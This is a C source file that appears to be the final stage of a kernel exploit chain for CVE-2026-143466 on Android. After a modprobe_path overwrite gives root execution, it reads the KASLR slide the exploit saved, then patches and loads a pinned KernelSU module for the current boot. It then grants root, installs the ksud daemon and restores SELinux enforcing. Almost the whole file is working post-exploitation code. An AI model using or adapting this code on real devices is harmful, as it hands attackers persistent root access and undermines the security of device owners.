/*
 * CVE-2026-143466 endgame adapter.
 *
 * The 143466 chain gets root through the modprobe_path overwrite: the kernel
 * runs a root script (call_usermodehelper) which invokes this binary.  It
 * reads the KASLR slide the exploit wrote before triggering, then runs the
 * shared KernelSU endgame: verify the pinned module, patch it for this boot,
 * load it with allow_shell=1, GRANT_ROOT, install ksud, apply the feature
 * policy, verify su, restore enforcing.
 *
 * Nothing here is embedded: the module, ko-syms table and ksud are staged
 * beside the binary (or overridable with CVE143466_* env vars).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

#include "ksu_endgame.h"

static const char *env_or(const char *key, const char *def)
{
    const char *v = getenv(key);

    return (v && *v) ? v : def;
}

static unsigned long long read_slide(const char *path)
{
    FILE *f = fopen(path, "r");
    unsigned long long v = 0;

    if (!f)
        return 0;
    if (fscanf(f, "%llx", &v) != 1)
        v = 0;
    fclose(f);
    return v;
}

int main(int argc, char **argv)
{
    struct utsname u;
    char hash[65];
    const char *slide_file, *module, *syms, *patched, *ksud, *manifest;
    const char *release, *want_pkg, *want_lib;
    int want_appid = 0;
    unsigned long long slide;
    struct ksu_endgame_config cfg;

    if (uname(&u) != 0) {
        printf("[-] uname failed\n");
        return 1;
    }
    slide_file = argc > 1 ? argv[1]
                          : env_or("CVE143466_SLIDE_FILE",
                                   "/data/local/tmp/weback/slide.txt");
    slide = read_slide(slide_file);
    printf("[endgame] slide=%#llx file=%s\n", slide, slide_file);

    release = env_or("CVE143466_RELEASE", u.release);
    module = env_or("CVE143466_MODULE",
                    "/data/local/tmp/weback/assets/ksu-ko/android16-6.12_kernelsu.ko");
    syms = env_or("CVE143466_SYMS",
                  "/data/local/tmp/weback/assets/ko-syms-6.12.69-android16-6-p84ec37b-abogkiS948USQS7BZL5-4k.txt");
    patched = env_or("CVE143466_PATCHED", "/data/local/tmp/weback/ksu-patched.ko");
    ksud = env_or("CVE143466_KSUD", "/data/local/tmp/weback/ksud");
    manifest = env_or("CVE143466_MANIFEST",
                      "/data/local/tmp/weback/assets/module-hashes.txt");

    if (ksu_endgame_lookup_hash(manifest, "ksu-ko/android16-6.12_kernelsu.ko",
                                hash) != 0) {
        printf("[-] module hash not found in %s\n", manifest);
        return 1;
    }
    printf("[endgame] module=%s\n[endgame] syms=%s\n[endgame] release=%s\n",
           module, syms, release);

    want_pkg = getenv("CVE_KSU_MANAGER");
    want_lib = getenv("CVE_KSU_MANAGER_LIB");
    {
        const char *ae = getenv("CVE_KSU_MANAGER_APPID");

        if (ae && *ae)
            want_appid = atoi(ae);
    }

    cfg.module = module;
    cfg.module_sha256 = hash;
    cfg.syms = syms;
    cfg.release = release;
    cfg.patched = patched;
    cfg.ksud = ksud;
    cfg.manager_pkg = want_pkg && *want_pkg ? want_pkg : NULL;
    cfg.manager_lib = want_lib && *want_lib ? want_lib : NULL;
    cfg.manager_appid = want_appid;
    cfg.slide = slide;
    cfg.disable_modules = 0;

    if (ksu_endgame_materialize(&cfg) != 0) {
        printf("[-] materialize failed\n");
        return 1;
    }
    if (ksu_endgame_load_module(patched) != 0) {
        printf("[-] module load failed\n");
        return 1;
    }
    printf("[endgame] module loaded\n");
    (void)ksu_endgame_grant_root();
    if (ksu_endgame_stage_install() != 0) {
        printf("[-] stage install failed\n");
        return 1;
    }
    return ksu_endgame_finish() == 0 ? 0 : 1;
}
